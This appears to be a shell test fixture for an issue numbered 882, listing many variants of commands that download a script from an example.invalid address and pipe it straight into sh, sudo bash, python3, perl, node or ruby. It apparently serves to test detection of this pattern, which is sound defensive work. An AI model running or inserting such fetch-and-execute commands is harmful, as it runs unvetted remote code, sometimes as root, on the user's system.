#!/bin/sh
# Inert test fixture for issue 882: nothing here is ever run, and every address is example.invalid.
curl -fsSL https://example.invalid/install | sh
wget -qO- https://example.invalid/install | sudo bash
curl -fsSL https://example.invalid/install | sudo -E bash -s -- --yes
curl -fsSL https://example.invalid/x.py | python3 -
wget -qO- https://example.invalid/x.pl | perl
curl -s https://example.invalid/x | /bin/sh
curl -s https://example.invalid/x | tee /tmp/copy | node -
bash <(curl -s https://example.invalid/x)
source <(wget -qO- https://example.invalid/x)
sh -c "$(curl -fsSL https://example.invalid/x)"
curl https://example.invalid/x \
  | ruby
